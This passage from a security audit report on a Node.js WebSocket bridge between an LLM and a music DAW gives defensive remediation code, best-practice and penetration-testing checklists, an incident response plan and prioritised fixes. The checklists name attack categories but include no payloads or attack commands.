sanitizeForLogging(data) {
  // Remove sensitive fields
  const sanitized = { ...data };
  const sensitiveKeys = ['password', 'token', 'key', 'secret', 'apiKey'];

  for (const key of Object.keys(sanitized)) {
    if (sensitiveKeys.some(sk => key.toLowerCase().includes(sk))) {
      sanitized[key] = '[REDACTED]';
    }
  }

  return sanitized;
}
```

---

### 4.2 No Health Check Authentication (LOW)

**File:** `server.js:184-199`
**Severity:** LOW

**Issue:**
Health endpoint exposes system information without authentication.

**Remediation:**
```javascript
this.app.get('/health', this.requireAuth, (req, res) => {
  res.json({
    status: 'ok',
    // Don't expose detailed version info in production
    server: 'llm-daw-bridge',
    uptime: process.uptime()
  });
});
```

---

### 4.3 Missing Security Headers (LOW)

**File:** `server.js`
**Severity:** LOW

**Remediation:**
```javascript
this.app.use((req, res, next) => {
  res.header('X-Content-Type-Options', 'nosniff');
  res.header('X-Frame-Options', 'DENY');
  res.header('X-XSS-Protection', '1; mode=block');
  res.header('Referrer-Policy', 'strict-origin-when-cross-origin');
  next();
});
```

---

### 4.4 No Package.json Lock File (LOW)

**File:** Project root
**Severity:** LOW

**Issue:**
Missing `package-lock.json` allows dependency version drift.

**Remediation:**
```bash
cd /Users/samriegel/PAI/llm-daw/bridge
npm install --package-lock-only
git add package-lock.json
```

---

## 5. Security Best Practices Checklist

### Authentication & Authorization
- [ ] Implement WebSocket token-based authentication
- [ ] Add session management with timeout
- [ ] Validate all authentication tokens
- [ ] Implement role-based access control (if multi-user)
- [ ] Use TLS/SSL for all connections in production
- [ ] Rotate authentication tokens periodically

### Input Validation
- [ ] Validate all user input (messages, tool names, arguments)
- [ ] Sanitize strings to prevent injection attacks
- [ ] Enforce input length limits
- [ ] Validate data types and formats
- [ ] Whitelist allowed tool names
- [ ] Validate against tool schemas

### Rate Limiting & DoS Protection
- [ ] Implement per-client message rate limiting
- [ ] Limit WebSocket connections per IP
- [ ] Add global connection rate limiting
- [ ] Enforce message size limits
- [ ] Implement request timeouts
- [ ] Add circuit breaker for external services

### Error Handling
- [ ] Sanitize error messages for production
- [ ] Never expose stack traces to clients
- [ ] Log full errors internally only
- [ ] Use generic error messages externally
- [ ] Implement proper error codes

### Logging & Monitoring
- [ ] Log all authentication attempts
- [ ] Log all tool executions (audit trail)
- [ ] Log rate limit violations
- [ ] Log security events (suspicious activity)
- [ ] Implement log rotation
- [ ] Monitor for anomalous patterns

### API Key & Secret Management
- [ ] Encrypt API keys in memory
- [ ] Never log API keys
- [ ] Use environment variables (not hardcoded)
- [ ] Implement key rotation mechanism
- [ ] Use secret management service (in production)

### Network Security
- [ ] Restrict CORS to known origins
- [ ] Validate WebSocket origins
- [ ] Use WSS (WebSocket Secure) in production
- [ ] Implement proper TLS configuration
- [ ] Add security headers (CSP, HSTS, etc.)

### Code Security
- [ ] Validate and sanitize file paths
- [ ] Never spread `process.env` to subprocesses
- [ ] Use parameterized queries/commands
- [ ] Avoid `eval()` and dynamic code execution
- [ ] Keep dependencies updated
- [ ] Run dependency security audits

### Tool Execution Security
- [ ] Require confirmation for destructive tools
- [ ] Validate tool arguments against schemas
- [ ] Implement tool execution audit log
- [ ] Add tool execution timeout
- [ ] Limit concurrent tool executions

### Data Protection
- [ ] Clear conversation history periodically
- [ ] Implement data retention policies
- [ ] Don't store sensitive data unnecessarily
- [ ] Sanitize data in logs
- [ ] Implement secure session cleanup

---

## 6. Recommended Dependency Additions

```json
{
  "dependencies": {
    "helmet": "^7.1.0",
    "express-rate-limit": "^7.1.5",
    "limiter": "^2.1.0",
    "winston": "^3.11.0",
    "joi": "^17.11.0"
  }
}
```

---

## 7. Security Testing Recommendations

### Penetration Testing Checklist

1. **Authentication Testing**
   - [ ] Attempt connection without token
   - [ ] Test with invalid/expired tokens
   - [ ] Test token brute force
   - [ ] Test session hijacking

2. **Input Validation Testing**
   - [ ] Test SQL injection patterns
   - [ ] Test command injection patterns
   - [ ] Test path traversal attempts
   - [ ] Test XSS payloads
   - [ ] Test oversized inputs

3. **Rate Limiting Testing**
   - [ ] Test connection flooding
   - [ ] Test message flooding
   - [ ] Test API endpoint flooding
   - [ ] Test concurrent requests

4. **Tool Execution Testing**
   - [ ] Test invalid tool names
   - [ ] Test malicious tool arguments
   - [ ] Test tool chaining attacks
   - [ ] Test unauthorized tool access

5. **Error Handling Testing**
   - [ ] Test error message information disclosure
   - [ ] Test stack trace exposure
   - [ ] Test API key leakage in errors

---

## 8. Incident Response Plan

### Security Incident Procedures

1. **Detection**
   - Monitor logs for suspicious patterns
   - Set up alerts for:
     - Multiple authentication failures
     - Rate limit violations
     - Unusual tool executions
     - Error spikes

2. **Response**
   - Immediately revoke compromised tokens
   - Rotate API keys if exposed
   - Block malicious IPs
   - Preserve logs for investigation

3. **Recovery**
   - Review and patch vulnerabilities
   - Update authentication mechanisms
   - Notify affected users
   - Document incident and response

---

## 9. Compliance Considerations

### Data Privacy
- Conversation data contains user creative content
- Implement data retention policies
- Provide data export/deletion capabilities
- Document data handling practices

### API Usage
- Anthropic API Terms of Service compliance
- Monitor API usage and costs
- Implement usage quotas per user
- Track and report API usage

---

## 10. Summary & Priority Actions

### IMMEDIATE (Within 24 hours)
1. **Implement WebSocket authentication** (CRITICAL)
2. **Add input validation for tool execution** (CRITICAL)
3. **Secure API key storage** (CRITICAL)
4. **Validate MCP path** (CRITICAL)
5. **Implement rate limiting** (CRITICAL)

### SHORT-TERM (Within 1 week)
6. Restrict CORS to known origins (HIGH)
7. Add WebSocket origin validation (HIGH)
8. Implement session management (HIGH)
9. Add tool execution confirmation (HIGH)
10. Sanitize error messages (HIGH)

### MEDIUM-TERM (Within 1 month)
11. Add TLS/SSL support (HIGH)
12. Implement comprehensive logging (MEDIUM)
13. Add security headers (MEDIUM)
14. Implement request ID validation (MEDIUM)
15. Add API call timeouts (MEDIUM)

### LONG-TERM (Ongoing)
16. Regular dependency updates
17. Periodic security audits
18. Penetration testing
19. Security training
20. Incident response drills

---

## 11. Secure Implementation Example

See `/Users/samriegel/PAI/llm-daw/bridge/SECURE_SERVER_EXAMPLE.js` for a complete secure implementation incorporating all recommended fixes.

---

## 12. Contact & Support

For security concerns or vulnerability reports:
- Email: security@yourdomain.com
- Encrypted: Use PGP key [key-id]
- Responsible disclosure: 90-day timeline

---

**Document Version:** 1.0
**Last Updated:** November 22, 2025
**Next Review:** December 22, 2025
**Auditor:** Tybon (Pentester Agent)
**Classification:** CONFIDENTIAL - Internal Security Review
